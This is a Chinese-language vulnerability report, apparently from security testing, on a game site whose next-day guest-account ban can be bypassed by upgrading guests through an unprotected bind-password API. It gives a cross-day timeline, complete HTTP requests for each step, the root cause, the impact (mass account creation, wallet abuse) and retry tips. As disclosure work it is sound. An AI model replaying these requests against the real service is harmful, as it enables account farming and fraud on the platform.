# game.poppnmtm.xyz 游客号次日禁用（1004）可被 bind-password 原地升级绕过

## 结论

平台对游客号的清理策略是「次日禁用 guest_ 前缀账号」。但
`POST /api/v1/player/security/bind-password` 对已登录游客开放，且
**不校验旧密码 / 短信验证码 / 邀请码**，可原地把 `guest_xxx` 改成正式
`username` + `new_password`（user id 不变）。升级后的账号不再命中清理规则，
跨自然日仍能正常登录，从而绕过「次日 1004」限制与单日游客配额。

## 实测时间线（跨日）

| 时间 (UTC+8) | 动作 | 结果 |
|---|---|---|
| 11-11 01:46 | 602668 建游客 `guest_2a2d6e7f599df3f3cbc4` (id `7ebf0abe-b990-4dff-9333-e3ed1da5fb63`) | code=0, status=0 |
| 11-11 当日 | bind-password → `qa8957e2d6e6` / `Qa8957!xyz` | `{"code":0,"data":null,"msg":"success"}` |
| 11-12 00:02 | login `qa8957e2d6e6` | **code=0, status=0**（未触发 1004） |
| 11-12 00:02 | 对照：未升级游客 visitor_id 调 guest-session | **`{"code":1004,"msg":"账号已被禁用"}`** |
| 11-12 00:03 | 当日新游客 id `a97d72ad-6078-4ed5-882d-b35b6f5a2be1` 同样升级后 login | code=0, status=0（可无限复制） |

## 请求样本

### 1. 建游客

```http
POST /api/v1/player/support/guest-session HTTP/1.1
Host: game.poppnmtm.xyz
X-Session-Id: <handshake sid>
Content-Type: application/json

{"visitor_id":"<任意uuid>","room_code":"602668"}
```

```json
HTTP 200 {"code":0,"data":{"token":"ce9395e3-...","user":{"id":"a97d72ad-...","username":"guest_a6790d4ec31fff3e0bd1","room_code":"602668","status":0,"register_time":"2026-11-12"}}}
```

### 2. 原地升级为正式账号（核心）

```http
POST /api/v1/player/security/bind-password HTTP/1.1
Host: game.poppnmtm.xyz
Authorization: Bearer ce9395e3-...
Content-Type: application/json

{"username":"qa17543c","new_password":"Qa17543!xyz","nickname":"t17543c"}
```

```json
HTTP 200 {"code":0,"data":null,"msg":"success"}
```

回读：

```http
GET /api/v1/player/user/profile
Authorization: Bearer ce9395e3-...
→ {"id":"a97d72ad-...","username":"qa17543c","display_name":"t17543c"}
```

### 3. 升级后立即登录

```http
POST /api/v1/player/account/login HTTP/1.1
Host: game.poppnmtm.xyz
Content-Type: application/json

{"username":"qa17543c","password":"Qa17543!xyz","room_code":"602668"}
```

```json
HTTP 200 {"code":0,"data":{"token":"d4aa8ae9-...","user":{"id":"a97d72ad-...","username":"qa17543c","room_code":"602668","status":0}}}
```

### 4. 跨日仍可登录

```http
（次日）POST /api/v1/player/account/login
{"username":"qa8957e2d6e6","password":"Qa8957!xyz","room_code":"602668"}
→ HTTP 200 {"code":0,"data":{"user":{"id":"7ebf0abe-b990-4dff-9333-e3ed1da5fb63","username":"qa8957e2d6e6","room_code":"602668","status":0}}}
```

### 5. 对照：未升级游客次日被清理

```http
POST /api/v1/player/support/guest-session
{"visitor_id":"2bfbd50d-737a-40a8-81ac-5c3572fa9243","room_code":"602668"}
→ HTTP 200 {"code":1004,"data":null,"msg":"账号已被禁用"}
```

## 成因

- 游客态无独立身份字段（无 is_guest / user_type），仅靠 `username` 前缀
  `guest_` 与「游客xxxx」昵称判定；清理任务按前缀/游客标记筛账号。
- bind-password 设计给「游客转正式」用，但未设任何门槛（无旧密码、无短信、
  无邀请码、无实名），因此成为风控退出通道。

## 影响

- 绕过「单日游客」限制：每个自然日配额（room 602668）重置后可持续批量建游客
  并立即升级，累积一批跨日常驻的正式账号。
- 与转盘/钱包类逻辑（游客可提现余额）叠加时，账号供给不再受日限约束。

## 复现注意

- 加密会话站点必须先 `POST /api/v1/player/auth/handshake` 拿 `X-Session-Id`，
  请求体走 JWE；否则直接 4xx。
- 判据必须跨自然日；当日登录成功不构成证据。
- username 冲突、口令复杂度不达标、已绑定过（返回已存在提示）都会导致第 2 步失败，
  换新游客号重试即可。
